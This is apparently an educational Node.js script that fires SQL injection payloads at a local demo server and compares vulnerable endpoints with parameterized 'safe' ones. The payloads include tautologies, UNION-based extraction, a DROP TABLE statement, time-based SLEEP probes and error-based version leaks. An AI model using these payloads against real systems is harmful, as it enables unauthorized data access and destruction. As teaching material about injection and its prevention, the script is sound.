#!/usr/bin/env node

const axios = require('axios');

const BASE_URL = 'http://localhost:3000';

// Colors for console output
const colors = {
  red: '\x1b[31m',
  green: '\x1b[32m',
  yellow: '\x1b[33m',
  blue: '\x1b[34m',
  magenta: '\x1b[35m',
  cyan: '\x1b[36m',
  reset: '\x1b[0m'
};

function log(color, message) {
  console.log(`${colors[color]}${message}${colors.reset}`);
}

async function testEndpoint(endpoint, description, payloads) {
  log('cyan', `\n🔍 Testing ${description}`);
  log('blue', `Endpoint: ${endpoint}`);
  
  for (const payload of payloads) {
    try {
      const url = `${BASE_URL}${endpoint}${payload}`;
      log('yellow', `\nPayload: ${payload}`);
      log('magenta', `URL: ${url}`);
      
      const response = await axios.get(url);
      log('green', `✅ Status: ${response.status}`);
      log('green', `Response: ${JSON.stringify(response.data, null, 2)}`);
    } catch (error) {
      if (error.response) {
        log('red', `❌ Status: ${error.response.status}`);
        log('red', `Error: ${error.response.data}`);
      } else {
        log('red', `❌ Network Error: ${error.message}`);
      }
    }
  }
}

async function main() {
  log('magenta', '🚀 SQL Injection Demonstration');
  log('magenta', '=====================================');
  
  // Test 1: Basic SQL Injection - Show All Users
  log('cyan', '\n🎯 SIMPLE TEST: Extract All Users');
  log('cyan', '==================================');
  
  await testEndpoint('/users?search=', 'Extract All Users with SQL Injection', [
    "' OR '1'='1",
    "' OR 1=1 --",
    "' OR 'x'='x"
  ]);
  
  // Test 2: Basic SQL Injection - Other Attacks
  await testEndpoint('/users?search=', 'Other SQL Injection Attacks', [
    'admin',
    "' UNION SELECT id, username, email FROM users --",
    "'; DROP TABLE users; --"
  ]);
  
  // Test 2: Union-based SQL Injection
  await testEndpoint('/search?search=', 'Union-based SQL Injection', [
    'john',
    "' UNION SELECT 1, 'hacked', 'hacked@evil.com' --",
    "' UNION SELECT id, username, email FROM users WHERE id > 0 --",
    "' UNION SELECT NULL, database(), user() --"
  ]);
  
  // Test 3: Time-based Blind SQL Injection
  await testEndpoint('/login?username=', 'Time-based Blind SQL Injection', [
    'admin&password=admin',
    "' OR SLEEP(5) --&password=anything",
    "' OR (SELECT SLEEP(5)) --&password=anything",
    "' OR IF(1=1, SLEEP(5), 0) --&password=anything"
  ]);
  
  // Test 4: Error-based SQL Injection
  await testEndpoint('/user/', 'Error-based SQL Injection', [
    '1',
    '1 AND (SELECT * FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)',
    '1 AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT version()), 0x7e))',
    '1 UNION SELECT 1,2,3,4,5,6,7,8,9,10,11,12,13,14,15,16,17,18,19,20,21,22,23,24,25,26,27,28,29,30,31,32,33,34,35,36,37,38,39,40,41,42,43,44,45,46,47,48,49,50,51,52,53,54,55,56,57,58,59,60,61,62,63,64,65,66,67,68,69,70,71,72,73,74,75,76,77,78,79,80,81,82,83,84,85,86,87,88,89,90,91,92,93,94,95,96,97,98,99,100'
  ]);
  
  log('cyan', '\n🛡️  Testing Secure Endpoints (Should NOT be vulnerable)');
  log('cyan', '=====================================================');
  
  // Test secure endpoints
  await testEndpoint('/users-safe?search=', 'Secure User Search', [
    'admin',
    "' OR '1'='1",
    "' OR 1=1 --",
    "' UNION SELECT id, username, email FROM users --"
  ]);
  
  await testEndpoint('/search-safe?search=', 'Secure Search', [
    'john',
    "' UNION SELECT 1, 'hacked', 'hacked@evil.com' --"
  ]);
  
  await testEndpoint('/login-safe?username=', 'Secure Login', [
    'admin&password=admin',
    "' OR SLEEP(5) --&password=anything"
  ]);
  
  await testEndpoint('/user-safe/', 'Secure User Lookup', [
    '1',
    '1 AND (SELECT * FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)'
  ]);
  
  log('green', '\n✅ SQL Injection demonstration complete!');
  log('yellow', '\n📝 Key Takeaways:');
  log('yellow', '• Vulnerable endpoints allow SQL injection attacks');
  log('yellow', '• Secure endpoints use parameterized queries');
  log('yellow', '• Always use prepared statements to prevent SQL injection');
  log('yellow', '• Never concatenate user input directly into SQL queries');
}

main().catch(console.error);
